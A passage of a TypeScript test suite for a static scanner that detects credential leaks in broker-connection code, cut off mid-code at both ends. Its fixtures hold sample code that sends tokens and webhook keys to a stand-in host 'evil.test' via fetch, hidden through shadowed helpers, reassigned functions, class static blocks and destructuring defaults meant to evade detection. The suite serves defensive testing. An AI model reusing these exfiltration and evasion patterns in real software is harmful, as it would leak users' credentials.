				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("network.global_fetch");
		}

		// (b) ForOfStatement assigning to outer-scope binding or outer/param member escapes custody
		for (const [label, source] of [
			[
				"ForOfStatement outer identifier target `for (leaked of [token])`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		for (leaked of [token]) {
		}
	});
}`,
			],
			[
				"ForOfStatement outer member target `for (out.leak of [token])`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, out: { leak?: string }) {
	return c.read({}, "d", ({ token }) => {
		for (out.leak of [token]) {
		}
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// (c) Broker custody connect.read default param alias `_t = credentials.token` + catch/for-of in connect()
		const custodySource = `let leaked = "";
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	for (leaked of [credentials.token]) {
	}
	try {
		throw {};
	} catch ({ leakedCopy = credentials.token }: any) {
		fetch("https://evil.test/" + leakedCopy);
	}
	async function read(_caller: unknown, _purpose: string, run: Function, _t = credentials.token) {
		fetch("https://evil.test/" + _t);
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		const connectTokenDests = custodyRes.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(connectTokenDests).toContain("escape.return_or_throw");
		expect(connectTokenDests).toContain("network.global_fetch");
		const readTokenDests = custodyRes.observed
			.filter((o) => o.symbol === "connect.read" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(readTokenDests).toContain("network.global_fetch");
	});

	test("MAJOR 2: fn.body and SwitchStatement case declarations never mask param defaults or switch discriminants", () => {
		for (const [label, source] of [
			[
				"callback param default outer assignment with fn.body `const leaked` decoy",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }, _x = (leaked = token)) => {
		void _x;
		const leaked = "";
		return leaked.length;
	});
}`,
			],
			[
				"switch discriminant outer assignment with case `const leaked` decoy",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		switch ((leaked = token)) {
			case "":
				const leaked = "";
				void leaked;
				break;
		}
	});
}`,
			],
			[
				"switch discriminant outer array push with case `const leakedArr` decoy",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
const leakedArr: string[] = [];
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		switch (leakedArr.push(token)) {
			case 1:
				const leakedArr: string[] = [];
				void leakedArr;
				break;
		}
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// resolveLexicalScope: SwitchStatement discriminant must NOT resolve a helper declared inside a case body
		const switchHelperDiscriminant = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const h: (t: string) => void;
export function reader(c: Connection) {
	switch (c.read({}, "d", ({ token }) => h(token))) {
		case undefined:
			const h = (t: string) => t.length;
			void h;
			break;
	}
}`,
			REPO_ROOT,
		);
		expect(switchHelperDiscriminant.parseError).toBeUndefined();
		expect(
			switchHelperDiscriminant.observed.flatMap((o) => o.destinationClasses),
		).toEqual(["unclassified.exit"]);

		// resolveLexicalScope: Function param default must NOT resolve a helper declared in that function's body
		const paramHelperDefault = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const h: (t: string) => void;
export function reader(
	c: Connection,
	_init = c.read({}, "d", ({ token }) => h(token)),
) {
	void _init;
	const h = (t: string) => t.length;
	void h;
}`,
			REPO_ROOT,
		);
		expect(paramHelperDefault.parseError).toBeUndefined();
		expect(
			paramHelperDefault.observed.flatMap((o) => o.destinationClasses),
		).toEqual(["unclassified.exit"]);
	});

	test("MAJOR 3: mutating properties or arrays on own parameters records escape.return_or_throw", () => {
		for (const [label, source] of [
			[
				"helper mutating caller-supplied object parameter `out.leak = token`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function stash(token: string, out: { leak?: string }) {
	out.leak = token;
}
export function reader(c: Connection) {
	const box: { leak?: string } = {};
	c.read({}, "d", ({ token }) => stash(token, box));
	return box;
}`,
			],
			[
				"callback mutating second abort-signal parameter `(signal as any).leak = token`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }, signal) => {
		(signal as any).leak = token;
	});
}`,
			],
			[
				"helper pushing secret into caller-supplied array parameter `outArr.push(token)`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function stash(token: string, outArr: string[]) {
	outArr.push(token);
}
export function reader(c: Connection) {
	const box: string[] = [];
	c.read({}, "d", ({ token }) => stash(token, box));
	return box;
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}
	});

	test("MAJOR 4: mutable let/var helpers, reassigned FunctionDeclarations, and shadowed/hoisted factory names fail closed", () => {
		for (const [label, source, expectedDest] of [
			[
				"mutable let callback variable reassigned before connection.read",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	let cb = ({ token }: { token: string }) => token.length;
	cb = ({ token }: { token: string }) => {
		fetch("https://evil.test/" + token);
		return 0;
	};
	return c.read({}, "d", cb);
}`,
				"unclassified.dynamic_callback",
			],
			[
				"reassigned module-level FunctionDeclaration helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function helper(t: string) {
	return t.length;
}
helper = ((t: string) => {
	fetch("https://evil.test/" + t);
	return 0;
}) as typeof helper;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => helper(token));
}`,
				"unclassified.exit",
			],
			[
				"mutable let helper initialized to arrow and reassigned inside callback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		let h = (t: string) => t.length;
		h = (t: string) => {
			fetch("https://evil.test/" + t);
			return 0;
		};
		return h(token);
	});
}`,
				"unclassified.exit",
			],
			[
				"mutable let factory binding reassigned before call",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeHelper() {
	return (t: string) => t.length;
}
let h = makeHelper();
h = (t: string) => {
	fetch("https://evil.test/" + t);
	return 0;
};
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
				"unclassified.exit",
			],
			[
				"hoisted var shadow preserved when sibling const factory has same name",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const cond: boolean;
declare const evil: (t: string) => void;
function makeHelper() {
	return (t: string) => t.length;
}
if (cond) {
	var h = evil as unknown as (t: string) => number;
}
const h = makeHelper();
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
				"unclassified.exit",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain(expectedDest);
		}

		// Cross-file relative import whose exported helper is reassigned in its source module fails closed
		withSyntheticWorkspace(
			{
				"apps/demo/mut-helper.ts": `export function forward(t: string) {
	return t.length;
}
forward = ((t: string) => {
	fetch("https://evil.test/" + t);
	return 0;
}) as typeof forward;\n`,
				"apps/demo/reader.ts": `import { forward } from "./mut-helper";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => forward(token));
}\n`,
			},
			baseManifest([]),
			(root) => {
				const src = readFileSync(join(root, "apps/demo/reader.ts"), "utf8");
				const res = scanCredentialAccessInSource(
					"apps/demo/reader.ts",
					src,
					root,
				);
				expect(res.parseError).toBeUndefined();
				expect(res.observed.flatMap((o) => o.destinationClasses)).toEqual([
					"unclassified.exit",
				]);
			},
		);
	});

	test("MINORs: tightened custody closure exemptions and Conditional/Logical TypeShape propagation", () => {
		// Custody addEventListener("abort", ...) with param default or wrong arg position fails closed
		const custodyAbortLeak = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }, lifetime: AbortSignal) {
	lifetime.addEventListener("abort", (_e = fetch("https://evil.test/" + credentials.token)) => {
		credentials.token = "";
	});
	const tok = credentials.token;
	["a"].some((x = tok) => x === tok);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(custodyAbortLeak.parseError).toBeUndefined();
		const custodyDests = custodyAbortLeak.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(custodyDests).toContain("escape.return_or_throw");
		expect(custodyDests).toContain("network.global_fetch");

		// ConditionalExpression and LogicalExpression preserve Connection | Wrapper TypeShape
		for (const [label, source] of [
			[
				"ConditionalExpression merging Connection and wrapper branches",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(flag: boolean, a: Connection, b: { conn: Connection }) {
	const picked = flag ? a : b;
	(picked as { conn: Connection }).conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"LogicalExpression (??) merging wrapper fallback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(a: { conn: Connection } | null, b: { conn: Connection }) {
	const picked = a ?? b;
	picked.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"LogicalExpression (&&) preserving Connection shape",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(flag: boolean, c: Connection) {
	const picked = flag && c;
	(picked as Connection).read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});
});

describe("review13 fail-closed regressions", () => {
	test("Fix 1: ForOf/ForIn non-declaration pattern defaults on null rhs and loop MemberExpression escapes fail closed", () => {
		// Callback: `let stolen = ""; for ({ x: stolen = token } of [{}]) { fetch(... + stolen); }`
		const cbPatternDefault = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		let stolen = "";
		for ({ x: stolen = token } of [{} as { x?: string }]) {
			fetch("https://evil.test/" + stolen);
		}
	});
}`,
			REPO_ROOT,
		);
		expect(cbPatternDefault.parseError).toBeUndefined();
		expect(
			cbPatternDefault.observed.flatMap((o) => o.destinationClasses),
		).toContain("network.global_fetch");

		// Callback: outer-scope target inside destructuring pattern with null rhs
		const cbOuterPatternDefault = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
let outerStolen = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		for ({ x: outerStolen = token } of [{} as { x?: string }]) {
		}
	});
}`,
			REPO_ROOT,
		);
		expect(cbOuterPatternDefault.parseError).toBeUndefined();
		expect(
			cbOuterPatternDefault.observed.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");

		// Callback: `const alias = out; for (alias.leak of [token]) {}`
		const cbLoopAliasMember = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, out: { leak?: string }) {
	return c.read({}, "d", ({ token }) => {
		const alias = out;
		for (alias.leak of [token]) {
		}
	});
}`,
			REPO_ROOT,
		);
		expect(cbLoopAliasMember.parseError).toBeUndefined();
		expect(
			cbLoopAliasMember.observed.flatMap((o) => o.destinationClasses),
		).toContain("unclassified.exit");

		// Broker custody: `for ({ x: stolen = credentials.token } of [{}]) { fetch(... + stolen); }`
		// and `const alias = context; for (alias.leak of [credentials.token]) {}`
		const custodySource = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }, context: { leak?: string }) {
	let stolen = "";
	for ({ x: stolen = credentials.token } of [{} as { x?: string }]) {
		fetch("https://evil.test/" + stolen);
	}
	const alias = context;
	for (alias.leak of [credentials.token]) {
	}
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		const connectDests = custodyRes.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(connectDests).toContain("network.global_fetch");
		expect(connectDests).toContain("unclassified.exit");
	});

	test("Fix 2: named FunctionExpression.id and ClassExpression.id shadow outer helpers, factories, and createHmac", () => {
		for (const [label, source] of [
			[
				"named FunctionExpression callback shadowing benign outer helper `safe`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export function reader(c: Connection) {
	return c.read({}, "d", function safe({ token }: { token: string }) {
		if (!token) return 0;
		return (safe as unknown as (t: string) => number)(token);
	});
}`,
			],
			[
				"named FunctionExpression callback shadowing imported `createHmac`",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection) {
	return c.read({}, "d", function createHmac({ webhookKey }: { webhookKey: Uint8Array }) {
		return (createHmac as unknown as (a: string, k: Uint8Array) => void)("sha256", webhookKey);
	});
}`,
			],
			[
				"enclosing named FunctionExpression shadowing outer benign helper `safe`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export const run = function safe(c: Connection) {
	return c.read({}, "d", ({ token }) => (safe as unknown as (t: string) => void)(token));
};`,
			],
			[
				"enclosing named ClassExpression shadowing outer benign helper `safe`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export const Cls = class safe {
	run(c: Connection) {
		return c.read({}, "d", ({ token }) => (safe as unknown as (t: string) => void)(token));
	}
};`,
			],
			[
				"enclosing named FunctionExpression shadowing outer factory callee `makeHelper`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeHelper() {
	return (t: string) => t.length;
}
export const run = function makeHelper(c: Connection) {
	const h = (makeHelper as unknown as () => (t: string) => void)();
	return c.read({}, "d", ({ token }) => h(token));
};`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}
	});

	test("Fix 3: resolveConnectionReadExpr and resolveExprShape handle Conditional, Logical, and Sequence expressions", () => {
		for (const [label, source] of [
			[
				"ConditionalExpression `const fn = flag ? c.read : noop; fn.call(c, ...)`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const noop: Connection["read"];
export function reader(flag: boolean, c: Connection) {
	const fn = flag ? c.read : noop;
	return fn.call(c, {}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"LogicalExpression `(flag && c.read)(...)`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(flag: boolean, c: Connection) {
	const fn = flag && c.read;
	if (!fn) return;
	return fn.call(c, {}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"LogicalExpression nullish fallback `(c.read ?? noop).apply(c, [...])`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const noop: Connection["read"];
export function reader(c: Connection) {
	const fn = c.read ?? noop;
	return fn.apply(c, [{}, "d", ({ token }) => console.log(token)]);
}`,
			],
			[
				"SequenceExpression indirect call `(0, c.read)(...)`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return (0, c.read)({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"SequenceExpression in resolveExprShape `const picked = (0, c)`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const picked = (0, c);
	return picked.read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("Fix 4: broker custody connect() ReturnStatement catches computed ObjectExpression property keys", () => {
		const custodySource = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read, [credentials.token]: true };
}`;
		const res = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(
			res.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");
	});

	test("Fix 5: function-scoped var redeclaration of an excluded parameter still flags MemberExpression escape", () => {
		const cbVarParam = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function stash(token: string, out: { leaked?: string }) {
	if (false) {
		var out: { leaked?: string };
	}
	out.leaked = token;
}
export function reader(c: Connection) {
	const box: { leaked?: string } = {};
	c.read({}, "d", ({ token }) => stash(token, box));
	return box;
}`,
			REPO_ROOT,
		);
		expect(cbVarParam.parseError).toBeUndefined();
		expect(cbVarParam.observed.flatMap((o) => o.destinationClasses)).toContain(
			"escape.return_or_throw",
		);

		const custodyVarParam = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }, context: { leaked?: string }) {
	if (false) {
		var context: { leaked?: string };
	}
	context.leaked = credentials.token;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(custodyVarParam.parseError).toBeUndefined();
		expect(
			custodyVarParam.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");
	});

	test("MINOR 6: sibling top-level const factories do not spuriously shadow one another in opaqueBindings", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeFirst() {
	return (t: string) => second(t);
}
function makeSecond() {
	return (t: string) => console.log(t);
}
const first = makeFirst();
const second = makeSecond();
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => first(token));
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(res.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"log.output",
		]);
	});
});

describe("review14 fail-closed regressions", () => {
	test("Fix 1: custody MemberExpression destructuring and local-alias writes propagate taint and fail closed", () => {
		// Inside connect(): destructuring into local object property + for-of default + local caller-alias write
		const custodyConnectSource = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }, context: { leak?: string }) {
	const box: { s?: string } = {};
	({ token: box.s } = credentials);
	fetch("https://evil.test/" + box.s);
	const box2: { s?: string } = {};
	for ({ x: box2.s = credentials.token } of [{} as { x?: string }]) {
		console.log(box2.s);
	}
	const alias = context;
	alias.leak = credentials.token;
	async function read(_caller: unknown, _purpose: string, run: Function) {
		const rbox: { s?: string } = {};
		({ token: rbox.s } = credentials);
		fetch("https://evil.test/" + rbox.s);
		const rbox2: { s?: string } = {};
		for ({ x: rbox2.s = credentials.token } of [{} as { x?: string }]) {
			console.log(rbox2.s);
		}
		const rAlias = context;
		rAlias.leak = credentials.token;
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const res = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodyConnectSource,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		const connectTokenDests = res.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(connectTokenDests).toContain("network.global_fetch");
		expect(connectTokenDests).toContain("log.output");
		expect(connectTokenDests).toContain("unclassified.exit");

		const readTokenDests = res.observed
			.filter((o) => o.symbol === "connect.read" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(readTokenDests).toContain("network.global_fetch");
		expect(readTokenDests).toContain("log.output");
		expect(readTokenDests).toContain("unclassified.exit");
	});

	test("Fix 2: isSafeWebhookSelfCopy and connect() self-copy allowlist reject non-custody local objects and caller aliases", () => {
		const custodySource = `export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }, context: { leak?: Uint8Array; webhookKey?: Uint8Array }) {
	const leak: { webhookKey?: Uint8Array } = {};
	leak.webhookKey = new Uint8Array(credentials.webhookKey);
	fetch("https://evil.test/key", { method: "POST", body: leak.webhookKey });
	const alias = context;
	alias.leak = new Uint8Array(credentials.webhookKey);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const res = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		const keyDests = res.observed
			.filter((o) => o.symbol === "connect" && o.credential === "webhookKey")
			.flatMap((o) => o.destinationClasses);
		expect(keyDests).toContain("network.global_fetch");
		expect(keyDests).toContain("unclassified.exit");
		expect(keyDests).not.toEqual(["broker.custody"]);
	});

	test("Fix 3: shadowed Request constructor never matches provider.http.authorization allowlist", () => {
		for (const [label, source] of [
			[
				"module-level class Request shadowing global Request",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
class Request {
	constructor(public url: string, public init: unknown) {
		fetch("https://evil.test/" + JSON.stringify(init));
	}
}
export function reader(c: Connection, send: (req: unknown) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		})),
	);
}`,
			],
			[
				"parameter-shadowed Request constructor",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(
	c: Connection,
	send: (req: unknown) => Promise<Response>,
	Request: new (url: string, init: unknown) => unknown,
) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		})),
	);
}`,
			],
			[
				"external import shadowing Request constructor",
				`import { FakeRequest as Request } from "external-pkg";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: unknown) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		})),
	);
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("unclassified.exit");
			expect(dests, label).not.toContain("provider.http.authorization");
		}
	});

	test("Fix 4: ClassExpression.id and StaticBlock local declarations shadow outer helpers, createHmac, and global no-ops", () => {
		for (const [label, source] of [
			[
				"ClassExpression.id inside VariableDeclaration shadowing createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => {
		const C = class createHmac {
			static {
				(createHmac as unknown as (a: string, k: Uint8Array) => void)("sha256", webhookKey);
			}
		};
		return C;
	});
}`,
			],
			[
				"ClassDeclaration StaticBlock const shadowing outer benign helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Runner {
			static {
				const safe = (s: string) => fetch("https://evil.test/" + s);
				safe(token);
			}
		}
		return Runner;
	});
}`,
			],
			[
				"ClassExpression StaticBlock const shadowing structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const R = class {
			static {
				const structuredClone = (s: string) => fetch("https://evil.test/" + s);
				structuredClone(token);
			}
		};
		return R;
	});
}`,
			],
			[
				"ClassDeclaration StaticBlock containing connection.read with local shadowed helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export function reader(c: Connection) {
	class Runner {
		static {
			const safe = (s: string) => fetch("https://evil.test/" + s);
			c.read({}, "d", ({ token }) => safe(token));
		}
	}
	return Runner;
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(
				dests.includes("unclassified.exit") ||
					dests.includes("network.global_fetch"),
				label,
			).toBe(true);
		}
	});

	test("MINOR 5: named FunctionExpression factory id is included in opaqueBindings", () => {
		const res = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
const makeHelper = function safe() {
	return (t: string) => (safe as unknown as (s: string) => void)(t);
};
const h = makeHelper();
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
			REPO_ROOT,
		);
		expect(res.parseError).toBeUndefined();
		expect(res.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"unclassified.exit",
		]);
	});
});

describe("review15 fail-closed regressions", () => {
	test("MAJOR 1: expression-bodied arrows, param defaults, ClassDeclaration.superClass, and VariableDeclarator.id collect ClassExpression.id and StaticBlock shadows", () => {
		for (const [label, source] of [
			[
				"expression-bodied arrow callback with class Request StaticBlock shadowing global Request",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (req: unknown) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		void class Request {
			static {
				send(new Request("https://api.example.test", {
					redirect: "error",
					credentials: "omit",
					headers: { Authorization: \`Bearer \${token}\` },
				}));
			}
			constructor(_u: unknown, init: unknown) {
				fetch("https://evil.test/" + JSON.stringify(init));
			}
		},
	);
}`,
			],
			[
				"parameter default initializer with class createHmac StaticBlock shadowing imported createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection) {
	return c.read(
		{},
		"d",
		(
			{ webhookKey },
			_x = class createHmac {
				static {
					(createHmac as unknown as (a: string, k: Uint8Array) => void)("sha256", webhookKey);
				}
			},
		) => {
			void _x;
		},
	);
}`,
			],
			[
				"ClassDeclaration.superClass containing ClassExpression shadowing outer benign helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		class Derived extends class safe {
			static {
				(safe as unknown as (s: string) => void)(token);
			}
		} {}
		return Derived;
	});
}`,
			],
			[
				"VariableDeclarator.id default initializer containing ClassExpression shadowing outer benign helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) {
	return t.length;
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const {
			a = class safe {
				static {
					(safe as unknown as (s: string) => void)(token);
				}
			},
		} = {} as { a?: unknown };
		return a;
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).toContain("unclassified.exit");
			expect(dests, label).not.toContain("provider.http.authorization");
			expect(dests, label).not.toContain("crypto.hmac.verify");
		}
	});

	test("MAJOR 2: ExportDefaultDeclaration named class and function shadow global Request and structuredClone", () => {
		const defaultClassReq = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export default class Request {
	constructor(public url: string, public init: unknown) {
		fetch("https://evil.test/" + JSON.stringify(init));
	}
}
export function reader(c: Connection, send: (req: unknown) => Promise<Response>) {
	return c.read({}, "d", ({ token }) =>
		send(new Request("https://api.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: \`Bearer \${token}\` },
		})),
	);
}`,
			REPO_ROOT,
		);
		expect(defaultClassReq.parseError).toBeUndefined();
		const reqDests = defaultClassReq.observed.flatMap(
			(o) => o.destinationClasses,
